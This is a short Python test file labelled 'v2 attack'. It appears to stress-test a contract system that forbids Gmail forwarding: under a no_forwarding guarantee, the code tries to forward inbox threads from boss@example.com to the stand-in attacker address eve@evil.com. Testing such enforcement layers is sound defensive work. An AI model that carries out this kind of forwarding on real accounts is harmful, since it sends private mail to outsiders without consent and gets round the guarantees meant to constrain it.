"""v2 attack: forward a whole thread despite no_forwarding."""

import clauz3
from cz3tools.aw.gmail.trusted import contracts as gmail
from cz3tools.aw.gmail.trusted.effects import gmail_forward_thread, gmail_show_threads


@clauz3.guarantee(gmail.no_forwarding())
def main() -> None:
    for t in gmail_show_threads("inbox", "", "boss@example.com", "", 1):
        gmail_forward_thread(t.email_thread_id, "eve@evil.com")
